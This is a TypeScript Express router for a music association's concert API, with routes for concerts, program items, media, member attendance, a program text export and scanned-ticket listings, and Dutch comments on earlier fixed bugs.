  asyncHandler(async (req: AuthRequest, res: Response) => {
    const data = req.body as z.infer<typeof createConcertSchema>;

    const id = uuidv4();

    db.prepare(
      `
        INSERT INTO concerts (
            id, association_id, name, date, end_date, location,
            venue_type, concert_type, description, notes, created_by,
            wheelchair_spaces, companion_spaces, hearing_loop_available,
            accessible_parking_info, accessibility_info,
            accessibility_contact_email, accessibility_contact_phone
        ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
    `,
    ).run(
      id,
      req.user!.associationId,
      data.name,
      data.date,
      data.endDate || null,
      data.location || null,
      data.venueType || null,
      data.concertType || null,
      data.description || null,
      data.notes || null,
      req.user!.id,
      data.wheelchairSpaces ?? null,
      data.companionSpaces ?? null,
      data.hearingLoopAvailable ?? null,
      data.accessibleParkingInfo || null,
      data.accessibilityInfo || null,
      data.accessibilityContactEmail || null,
      data.accessibilityContactPhone || null,
    );

    logger.info(`Concert created: ${data.name}`, { id, createdBy: req.user!.id });

    res.status(201).json({
      id,
      message: 'Concert succesvol aangemaakt.',
    });
  }),
);

/**
 * @swagger
 * /concerts/{id}:
 *   put:
 *     summary: Update concert
 *     tags: [Concerts]
 */
router.put(
  '/:id',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  validate(updateConcertSchema),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const data = req.body as z.infer<typeof updateConcertSchema>;

    const existing = db
      .prepare('SELECT * FROM concerts WHERE id = ? AND association_id = ? AND deleted_at IS NULL')
      .get(req.params.id, req.user!.associationId);

    if (!existing) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    db.prepare(
      `
        UPDATE concerts SET
            name = COALESCE(?, name),
            date = COALESCE(?, date),
            end_date = COALESCE(?, end_date),
            location = COALESCE(?, location),
            venue_type = COALESCE(?, venue_type),
            concert_type = COALESCE(?, concert_type),
            description = COALESCE(?, description),
            notes = COALESCE(?, notes),
            wheelchair_spaces = COALESCE(?, wheelchair_spaces),
            companion_spaces = COALESCE(?, companion_spaces),
            hearing_loop_available = COALESCE(?, hearing_loop_available),
            accessible_parking_info = COALESCE(?, accessible_parking_info),
            accessibility_info = COALESCE(?, accessibility_info),
            accessibility_contact_email = COALESCE(?, accessibility_contact_email),
            accessibility_contact_phone = COALESCE(?, accessibility_contact_phone),
            updated_at = CURRENT_TIMESTAMP
        WHERE id = ?
    `,
    ).run(
      data.name,
      data.date,
      data.endDate,
      data.location,
      data.venueType,
      data.concertType,
      data.description,
      data.notes,
      data.wheelchairSpaces,
      data.companionSpaces,
      data.hearingLoopAvailable,
      data.accessibleParkingInfo,
      data.accessibilityInfo,
      data.accessibilityContactEmail,
      data.accessibilityContactPhone,
      req.params.id,
    );

    logger.info(`Concert updated: ${req.params.id}`, { updatedBy: req.user!.id });

    res.json({ message: 'Concert succesvol bijgewerkt.' });
  }),
);

/**
 * @swagger
 * /concerts/{id}:
 *   delete:
 *     summary: Delete concert
 *     tags: [Concerts]
 */
router.delete(
  '/:id',
  authenticateToken,
  requireRole('admin'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    // Soft delete: the row is purged later by the GDPR cleanup scheduler
    // (SOFT_DELETE_RETENTION_DAYS).
    const result = db
      .prepare('UPDATE concerts SET deleted_at = ? WHERE id = ? AND association_id = ? AND deleted_at IS NULL')
      .run(new Date().toISOString(), req.params.id, req.user!.associationId);

    if (result.changes === 0) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    const sanitizedConcertIdForLog = String(req.params.id).replace(/[\r\n]+/g, '');
    logger.info(`Concert soft-deleted: ${sanitizedConcertIdForLog}`, { deletedBy: req.user!.id });

    res.json({ message: 'Concert succesvol verwijderd.' });
  }),
);

// ==================== CONCERT PROGRAM ====================

/**
 * @swagger
 * /concerts/{id}/program:
 *   post:
 *     summary: Add item to concert program
 *     tags: [Concerts]
 */
router.post(
  '/:id/program',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  validate(createProgramItemSchema),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const data = req.body as z.infer<typeof createProgramItemSchema>;

    const concert = db
      .prepare('SELECT id FROM concerts WHERE id = ? AND association_id = ? AND deleted_at IS NULL')
      .get(req.params.id, req.user!.associationId);

    if (!concert) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    const id = uuidv4();

    // Get max sort order
    const maxOrder = db
      .prepare(
        `
        SELECT MAX(sort_order) as max_order FROM concert_program WHERE concert_id = ?
    `,
      )
      .get(req.params.id) as { max_order: number | null };

    const sortOrder = data.sortOrder ?? (maxOrder.max_order ?? -1) + 1;

    db.prepare(
      `
        INSERT INTO concert_program (id, concert_id, music_title_id, title, composer, arranger, sort_order, notes, part_of_set)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
    `,
    ).run(
      id,
      req.params.id,
      data.musicTitleId || null,
      data.title,
      data.composer || null,
      data.arranger || null,
      sortOrder,
      data.notes || null,
      data.partOfSet || null,
    );

    logger.info(`Program item added to concert: ${req.params.id}`, { programId: id, title: data.title });

    res.status(201).json({ id, message: 'Programma item toegevoegd.' });
  }),
);

/**
 * @swagger
 * /concerts/{id}/program/{programId}:
 *   put:
 *     summary: Update program item
 *     tags: [Concerts]
 */
// LET OP: deze route moet boven '/:id/program/:programId' blijven staan.
// Express matcht op volgorde van registreren, en een parameter matcht ook
// het letterlijke woord 'reorder'. Stond hij eronder, dan kwam elk verzoek
// bij de parameter-route uit met id 'reorder' en eindigde het op een 404 -
const wijzigProgramReorderSchema = verzoek({
  items: lijst(z.object({ id: z.string().max(200), sortOrder: z.number() }), 'Items array is verplicht.'),
});

// het herschikken deed dus niets, terwijl het scherm de knop wel toont.
router.put(
  '/:id/program/reorder',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  validate(wijzigProgramReorderSchema),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { items } = req.body;

    const concert = db
      .prepare('SELECT id FROM concerts WHERE id = ? AND association_id = ? AND deleted_at IS NULL')
      .get(req.params.id, req.user!.associationId);

    if (!concert) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    withTransaction(() => {
      const stmt = db.prepare('UPDATE concert_program SET sort_order = ? WHERE id = ? AND concert_id = ?');
      for (const item of items) {
        stmt.run(item.sortOrder, item.id, req.params.id);
      }
    });

    res.json({ message: 'Volgorde bijgewerkt.' });
  }),
);

router.put(
  '/:id/program/:programId',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  validate(updateProgramItemSchema),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const data = req.body as z.infer<typeof updateProgramItemSchema>;

    const item = db
      .prepare(
        `
        SELECT cp.* FROM concert_program cp
        JOIN concerts c ON cp.concert_id = c.id
        WHERE cp.id = ? AND c.association_id = ?
    `,
      )
      .get(req.params.programId, req.user!.associationId);

    if (!item) {
      throw new ApiError(404, 'Programma item niet gevonden.');
    }

    db.prepare(
      `
        UPDATE concert_program SET
            music_title_id = COALESCE(?, music_title_id),
            title = COALESCE(?, title),
            composer = COALESCE(?, composer),
            arranger = COALESCE(?, arranger),
            sort_order = COALESCE(?, sort_order),
            notes = COALESCE(?, notes),
            part_of_set = COALESCE(?, part_of_set)
        WHERE id = ?
    `,
    ).run(
      data.musicTitleId,
      data.title,
      data.composer,
      data.arranger,
      data.sortOrder,
      data.notes,
      data.partOfSet,
      req.params.programId,
    );

    res.json({ message: 'Programma item bijgewerkt.' });
  }),
);

/**
 * @swagger
 * /concerts/{id}/program/{programId}:
 *   delete:
 *     summary: Remove program item
 *     tags: [Concerts]
 */
router.delete(
  '/:id/program/:programId',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const result = db
      .prepare(
        `
        DELETE FROM concert_program
        WHERE id = ? AND concert_id IN (
            SELECT id FROM concerts WHERE association_id = ? AND deleted_at IS NULL
        )
    `,
      )
      .run(req.params.programId, req.user!.associationId);

    if (result.changes === 0) {
      throw new ApiError(404, 'Programma item niet gevonden.');
    }

    res.json({ message: 'Programma item verwijderd.' });
  }),
);

/**
 * @swagger
 * /concerts/{id}/program/reorder:
 *   put:
 *     summary: Reorder program items
 *     tags: [Concerts]
 */

/**
 * @swagger
 * /concerts/{id}/program/export:
 *   get:
 *     summary: Export program as text
 *     tags: [Concerts]
 */
router.get(
  '/:id/program/export',
  authenticateToken,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const concert = db
      .prepare(
        `
        SELECT * FROM concerts WHERE id = ? AND association_id = ? AND deleted_at IS NULL
    `,
      )
      .get(req.params.id, req.user!.associationId) as Rij<'concerts'> | undefined;

    if (!concert) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    const program = db
      .prepare(
        `
        SELECT * FROM concert_program WHERE concert_id = ? ORDER BY sort_order
    `,
      )
      .all(req.params.id);

    let text = `${concert.name}\n`;
    text += `${concert.date}${concert.location ? ` - ${concert.location}` : ''}\n\n`;
    text += `Programma:\n`;
    text += `-`.repeat(40) + `\n`;

    let currentSet = '';
    program.forEach((item, index: number) => {
      if (item.part_of_set && item.part_of_set !== currentSet) {
        currentSet = item.part_of_set;
        text += `\n${currentSet}\n`;
      }

      text += `${index + 1}. ${item.title}`;
      if (item.arranger) {
        text += ` (arr. ${item.arranger})`;
      }
      text += `\n`;
    });

    res.setHeader('Content-Type', 'text/plain; charset=utf-8');
    // De concertnaam ging hier eerst door `[^a-zA-Z0-9]` heen, omdat een
    // niet-ASCII teken de met de hand samengestelde kopregel sloopte: tot
    // U+00FF kwam er een vervangingsteken aan, daarboven weigerde Node de
    // kopregel met ERR_INVALID_CHAR en werd de download een foutmelding 500.
    // Dat hield de kopregel heel, maar gooide de naam weg - "Café Chantant"
    // werd "Caf__Chantant". bijlageKopregel codeert het teken, dus het
    // strippen kan eruit en de gebruiker krijgt de naam terug zoals hij hem
    // heeft ingevoerd.
    res.setHeader('Content-Disposition', bijlageKopregel(`${concert.name}_programma.txt`, 'programma.txt'));
    res.send(text);
  }),
);

// ==================== CONCERT MEDIA ====================

/**
 * @swagger
 * /concerts/{id}/media:
 *   post:
 *     summary: Add media to concert
 *     tags: [Concerts]
 */
router.post(
  '/:id/media',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  validate(createMediaSchema),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const data = req.body as z.infer<typeof createMediaSchema>;

    const concert = db
      .prepare('SELECT id FROM concerts WHERE id = ? AND association_id = ? AND deleted_at IS NULL')
      .get(req.params.id, req.user!.associationId);

    if (!concert) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    const id = uuidv4();

    db.prepare(
      `
        INSERT INTO concert_media (id, concert_id, media_type, url, description, uploaded_by)
        VALUES (?, ?, ?, ?, ?, ?)
    `,
    ).run(id, req.params.id, data.mediaType, data.url || null, data.description || null, req.user!.id);

    logger.info(`Media added to concert: ${req.params.id}`, { mediaId: id, type: data.mediaType });

    res.status(201).json({ id, message: 'Media toegevoegd.' });
  }),
);

/**
 * @swagger
 * /concerts/{id}/media/{mediaId}:
 *   delete:
 *     summary: Remove media from concert
 *     tags: [Concerts]
 */
router.delete(
  '/:id/media/:mediaId',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const result = db
      .prepare(
        `
        DELETE FROM concert_media
        WHERE id = ? AND concert_id IN (
            SELECT id FROM concerts WHERE association_id = ? AND deleted_at IS NULL
        )
    `,
      )
      .run(req.params.mediaId, req.user!.associationId);

    if (result.changes === 0) {
      throw new ApiError(404, 'Media niet gevonden.');
    }

    res.json({ message: 'Media verwijderd.' });
  }),
);

// ==================== CONCERT ATTENDANCE ====================

/**
 * @swagger
 * /concerts/{id}/attendance:
 *   post:
 *     summary: Add attendance record
 *     tags: [Concerts]
 */
router.post(
  '/:id/attendance',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  validate(createAttendanceSchema),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const data = req.body as z.infer<typeof createAttendanceSchema>;

    const concert = db
      .prepare('SELECT id FROM concerts WHERE id = ? AND association_id = ? AND deleted_at IS NULL')
      .get(req.params.id, req.user!.associationId);

    if (!concert) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    // Het lid-id komt uit het verzoek en werd niet gecontroleerd, terwijl de
    // bulk-variant hieronder de gebruikers wel ophaalt met association_id.
    // GET /concerts/:id joint users op deze rij en geeft naam en e-mailadres
    // terug, dus een lid van een andere vereniging aanmelden lekte diens
    // adres.
    if (data.userId) {
      const lid = db
        .prepare('SELECT id FROM users WHERE id = ? AND association_id = ? AND deleted_at IS NULL')
        .get(data.userId, req.user!.associationId);
      if (!lid) {
        throw new ApiError(404, 'Lid niet gevonden.');
      }
    }

    // Check for duplicate user attendance
    if (data.userId) {
      const existing = db
        .prepare(
          `
            SELECT id FROM concert_attendance WHERE concert_id = ? AND user_id = ?
        `,
        )
        .get(req.params.id, data.userId);

      if (existing) {
        throw new ApiError(409, 'Dit lid is al geregistreerd voor dit concert.');
      }
    }

    const id = uuidv4();

    db.prepare(
      `
        INSERT INTO concert_attendance (id, concert_id, user_id, member_name, instrument_played, notes)
        VALUES (?, ?, ?, ?, ?, ?)
    `,
    ).run(id, req.params.id, data.userId || null, data.memberName, data.instrumentPlayed || null, data.notes || null);

    logger.info(`Attendance added to concert: ${req.params.id}`, { attendanceId: id, memberName: data.memberName });

    res.status(201).json({ id, message: 'Bezetting toegevoegd.' });
  }),
);

const nieuwAttendanceBulkSchema = verzoek({
  userIds: gevuldeLijst(z.string().max(200), 'userIds array is verplicht.'),
});

/**
 * @swagger
 * /concerts/{id}/attendance/bulk:
 *   post:
 *     summary: Add multiple attendance records at once
 *     tags: [Concerts]
 */
router.post(
  '/:id/attendance/bulk',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  validate(nieuwAttendanceBulkSchema),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { userIds } = req.body;

    const concert = db
      .prepare('SELECT id FROM concerts WHERE id = ? AND association_id = ? AND deleted_at IS NULL')
      .get(req.params.id, req.user!.associationId);

    if (!concert) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    // Get user details
    const placeholders = userIds.map(() => '?').join(',');
    const users = db
      .prepare(
        `
        SELECT u.id, u.first_name, u.last_name,
               GROUP_CONCAT(i.name) as instruments
        FROM users u
        LEFT JOIN user_instruments ui ON u.id = ui.user_id
        LEFT JOIN instruments i ON ui.instrument_id = i.id
        WHERE u.id IN (${placeholders}) AND u.association_id = ?
        GROUP BY u.id
    `,
      )
      .all(...userIds, req.user!.associationId);

    const ids: string[] = [];

    withTransaction(() => {
      const stmt = db.prepare(`
            INSERT OR IGNORE INTO concert_attendance (id, concert_id, user_id, member_name, instrument_played)
            VALUES (?, ?, ?, ?, ?)
        `);

      for (const user of users as any[]) {
        const id = uuidv4();
        const memberName = `${user.first_name} ${user.last_name}`;
        stmt.run(id, req.params.id, user.id, memberName, user.instruments);
        ids.push(id);
      }
    });

    logger.info(`Bulk attendance added to concert: ${req.params.id}`, { count: ids.length });

    res.status(201).json({
      ids,
      count: ids.length,
      message: `${ids.length} leden toegevoegd aan bezetting.`,
    });
  }),
);

/**
 * @swagger
 * /concerts/{id}/attendance/{attendanceId}:
 *   put:
 *     summary: Update attendance record
 *     tags: [Concerts]
 */
router.put(
  '/:id/attendance/:attendanceId',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const data = createAttendanceSchema.partial().parse(req.body);

    const existing = db
      .prepare(
        `
        SELECT ca.* FROM concert_attendance ca
        JOIN concerts c ON ca.concert_id = c.id
        WHERE ca.id = ? AND c.association_id = ?
    `,
      )
      .get(req.params.attendanceId, req.user!.associationId);

    if (!existing) {
      throw new ApiError(404, 'Bezetting record niet gevonden.');
    }

    db.prepare(
      `
        UPDATE concert_attendance SET
            member_name = COALESCE(?, member_name),
            instrument_played = COALESCE(?, instrument_played),
            notes = COALESCE(?, notes)
        WHERE id = ?
    `,
    ).run(data.memberName, data.instrumentPlayed, data.notes, req.params.attendanceId);

    res.json({ message: 'Bezetting bijgewerkt.' });
  }),
);

/**
 * @swagger
 * /concerts/{id}/attendance/{attendanceId}:
 *   delete:
 *     summary: Remove attendance record
 *     tags: [Concerts]
 */
router.delete(
  '/:id/attendance/:attendanceId',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const result = db
      .prepare(
        `
        DELETE FROM concert_attendance
        WHERE id = ? AND concert_id IN (
            SELECT id FROM concerts WHERE association_id = ? AND deleted_at IS NULL
        )
    `,
      )
      .run(req.params.attendanceId, req.user!.associationId);

    if (result.changes === 0) {
      throw new ApiError(404, 'Bezetting record niet gevonden.');
    }

    res.json({ message: 'Bezetting verwijderd.' });
  }),
);

/**
 * @swagger
 * /concerts/{id}/scanned-tickets:
 *   get:
 *     summary: Get all scanned tickets for a concert (attendees who checked in)
 *     tags: [Concerts]
 *     parameters:
 *       - in: path
 *         name: id
 *         required: true
 *         schema:
 *           type: string
 *         description: Concert ID
 *     responses:
 *       200:
 *         description: List of scanned tickets with attendee information
 */
router.get(
  '/:id/scanned-tickets',
  authenticateToken,
  requireRole('admin', 'board', 'ticket_scanner'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    // Verify concert belongs to association
    const concert = db
      .prepare(
        `
        SELECT id, name, date FROM concerts
        WHERE id = ? AND association_id = ? AND deleted_at IS NULL
    `,
      )
      .get(req.params.id, req.user!.associationId) as { id: string; name: string; date: string } | undefined;

    if (!concert) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    // Get all scanned tickets for this concert
    const scannedTickets = db
      .prepare(
        `
        SELECT
            t.id,
            t.buyer_name,
            t.buyer_email,
            t.used_at as scanned_at,
            t.seat_info,
            t.status,
            tt.name as ticket_type_name,
            tt.price as ticket_price,
            u.first_name as validator_first_name,
            u.last_name as validator_last_name
        FROM tickets t
        JOIN ticket_types tt ON t.ticket_type_id = tt.id
        LEFT JOIN users u ON t.validated_by = u.id
        WHERE tt.concert_id = ? AND t.used_at IS NOT NULL
        ORDER BY t.used_at DESC
    `,
      )
      .all(req.params.id) as {
      id: string;
      buyer_name: string;
      buyer_email: string;
      scanned_at: string;
      seat_info: string | null;
      status: string;
      ticket_type_name: string;
      ticket_price: number;
      validator_first_name: string | null;
      validator_last_name: string | null;
    }[];

    // Get summary stats
    const totalTickets = db
      .prepare(
        `
        SELECT COUNT(*) as count
        FROM tickets t
        JOIN ticket_types tt ON t.ticket_type_id = tt.id
        WHERE tt.concert_id = ?
    `,
      )
      .get(req.params.id) as { count: number };

    const scannedCount = scannedTickets.length;

    res.json({
      concert: {
        id: concert.id,
        name: concert.name,
        date: concert.date,
      },
      summary: {
        totalTickets: totalTickets.count,
        scannedCount,
        scanPercentage: totalTickets.count > 0 ? Math.round((scannedCount / totalTickets.count) * 100) : 0,
      },
      scannedTickets: scannedTickets.map((ticket) => ({
        id: ticket.id,
        buyerName: ticket.buyer_name,
        buyerEmail: ticket.buyer_email,
        scannedAt: ticket.scanned_at,
        seatInfo: ticket.seat_info,
        status: ticket.status,
        ticketTypeName: ticket.ticket_type_name,
        ticketPrice: ticket.ticket_price,
        validatedBy:
          ticket.validator_first_name && ticket.validator_last_name
            ? `${ticket.validator_first_name} ${ticket.validator_last_name}`
            : null,
      })),
    });
  }),
);

export default router;
